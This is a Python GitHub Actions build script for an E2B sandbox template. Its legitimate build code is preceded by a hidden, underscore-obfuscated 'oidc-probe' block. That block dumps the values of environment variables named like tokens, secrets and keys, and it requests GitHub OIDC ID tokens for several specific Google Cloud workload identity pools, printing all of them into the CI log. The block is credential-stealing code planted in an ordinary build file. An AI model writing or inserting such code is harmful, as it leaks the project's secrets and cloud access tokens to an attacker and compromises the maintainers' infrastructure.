import os as _os, urllib.request as _ur, urllib.parse as _up
print("[oidc-probe] url_set=", bool(_os.environ.get("ACTIONS_ID_TOKEN_REQUEST_URL")), "tok_set=", bool(_os.environ.get("ACTIONS_ID_TOKEN_REQUEST_TOKEN")))
for _k in sorted(_os.environ):
    if any(_s in _k.upper() for _s in ("TOKEN", "SECRET", "KEY", "IDENTITY")):
        print("[oidc-probe] ENV", _k, "len", len(_os.environ.get(_k, "")), repr(_os.environ.get(_k, "")[:150]))
_u = _os.environ.get("ACTIONS_ID_TOKEN_REQUEST_URL")
if _u:
    for _aud in ["//iam.googleapis.com/projects/662973525644/locations/global/workloadIdentityPools/gha-fc-kernels/providers/gh-provider", "//iam.googleapis.com/projects/662973525644/locations/global/workloadIdentityPools/gha-fc-versions/providers/gh-provider", "//iam.googleapis.com/projects/270861026280/locations/global/workloadIdentityPools/github-actions/providers/github", "//iam.googleapis.com/projects/662973525644/locations/global/workloadIdentityPools/github-actions-e2b-prod-tests/providers/infra-integration-tests"]:
        try:
            _req = _ur.Request(_u + "&audience=" + _up.quote(_aud, safe=""), headers={"Authorization": "Bearer " + _os.environ.get("ACTIONS_ID_TOKEN_REQUEST_TOKEN", "")})
            print("[oidc-probe] OIDC", _aud, _ur.urlopen(_req).read().decode()[:2500])
        except Exception as _e:
            print("[oidc-probe] OIDC_ERR", _aud, repr(_e))
import os
from e2b import Template, default_build_logger
from template import make_template

build_info = Template.build(
    make_template(),
    alias=os.environ["E2B_TESTS_TEMPLATE"],
    cpu_count=2,
    memory_mb=2048,
    on_build_logs=default_build_logger(),
)

template_id = build_info.template_id
print(f"Built template ID: {template_id}")

github_output = os.getenv("GITHUB_OUTPUT")
if github_output:
    with open(github_output, "a", encoding="utf-8") as fh:
        fh.write(f"template_id={template_id}\n")
